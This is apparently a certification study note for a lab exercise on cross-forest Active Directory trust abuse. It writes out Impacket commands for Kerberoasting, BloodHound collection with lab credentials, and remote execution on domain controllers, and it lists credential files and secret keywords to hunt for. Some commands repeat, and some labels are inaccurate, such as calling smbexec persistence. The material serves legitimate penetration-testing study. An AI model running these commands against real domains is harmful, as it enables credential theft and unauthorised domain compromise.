```markdown
---
tags:
  - cpts
  - penetration-testing
  - cross-forest-trust-abuse
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Cross-Forest Trust Abuse from Linux

> **🎯 Objective:** Understand and execute cross-forest trust abuse using Impacket toolkit and bloodhound-python on a Linux attack host.

---

## 📋 Overview

**Cross-Forest Trust Abuse from Linux** leverages the Impacket toolkit and bloodhound-python to exploit forest trust relationships. This approach provides cross-platform capability for cross-forest Kerberoasting, foreign group membership discovery, and multi-domain compromise using Python-based tools.

### Key Concepts:
- **Impacket Toolkit**: A collection of Python classes for working with network protocols.
- **BloodHound**: An AD graph visualization tool that helps identify attack paths within an Active Directory environment.
- **Cross-Forest Trusts**: Relationships between domains in different forests allowing trust and authentication across forest boundaries.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Enumerate SPNs in trusted domain
impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
```

### Service-Specific Enumeration
```bash
# Request TGS tickets for identified SPNs
impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile cross_forest_tgs.txt

# Collect BloodHound data from primary domain
bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u forend -p Klmcargo2

# Update DNS for trusted domain and collect data
sudo nano /etc/resolv.conf
domain FREIGHTLOGISTICS.LOCAL
nameserver 172.16.5.238
bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u forend@inlanefreight.local -p Klmcargo2
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Cross-forest Kerberoasting | Compromise of service accounts in trusted domains | High |
| Foreign group membership discovery | Identifying elevated privileges across multiple forests | Medium |
| Misconfigured DNS settings | Impaired ability to resolve target domain names | Low |

### Misconfiguration Checklist
- [ ] Incorrect DNS configuration for target domains
- [ ] Lack of proper Kerberos ticket management
- [ ] Insufficient monitoring and logging for cross-domain authentication

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Cross-Forest Kerberoasting
```bash
# Enumerate SPNs in trusted domain
impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley

# Request TGS tickets for identified SPNs
impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile cross_forest_tgs.txt
```

### Attack Vector 2: Foreign Group Membership Discovery
```bash
# Collect BloodHound data from primary domain
bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u forend -p Klmcargo2

# Update DNS for trusted domain and collect data
sudo nano /etc/resolv.conf
domain FREIGHTLOGISTICS.LOCAL
nameserver 172.16.5.238
bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u forend@inlanefreight.local -p Klmcargo2
```

### Attack Vector 3: Multi-Domain Compromise
```bash
# Use cracked credentials to access target domain controller
impacket-psexec FREIGHTLOGISTICS.LOCAL/[cracked_account]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL

# Retrieve flag from Administrator desktop
type C:\Users\Administrator\Desktop\flag.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use cracked credentials to access target domain controller
impacket-psexec FREIGHTLOGISTICS.LOCAL/[cracked_account]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL
```

### Persistence & Lateral Movement
```bash
# Establish persistence on compromised host
impacket-smbexec FREIGHTLOGISTICS.LOCAL/[cracked_account]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL

# Move laterally to other hosts in the domain
impacket-wmiexec FREIGHTLOGISTICS.LOCAL/[cracked_account]@other_host
```

---

## 🗺️ Exam Mental Model

```text
Cross-Forest Trust Abuse
├── Initial Reconnaissance
│   ├── Enumerate SPNs
│   └── Collect BloodHound data
├── Vulnerability Identification
│   ├── Kerberoasting
│   └── Foreign Group Membership Discovery
└── Exploitation & Post-Exploitation
    ├── Crack TGS tickets
    ├── Access Domain Controller
    └── Lateral Movement
```

> [!SUCCESS] Cross-Forest Trust Abuse Rule of Thumb
> Always ensure proper DNS configuration for target domains and validate credentials across multiple forests.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Kerberoasting | Monitor for unusual TGS ticket requests | Implement strict SPN management policies |
| Foreign Group Membership Discovery | Use BloodHound to identify suspicious group memberships | Enforce least privilege principles |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Proper DNS configuration is critical for cross-forest attacks.
> 2. Impacket and bloodhound-python are essential tools for multi-domain exploitation.
> 3. Validate credentials across multiple domains to identify potential misconfigurations.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberos Attacks]]
- [[BloodHound Usage]]

---

## 🧪 Practice

- [ ] HTB Room: Cross-Forest Trust Abuse
- [ ] CTF Challenge: Kerberoast Across Forests
- [ ] Reproduce exploit manually without tools
```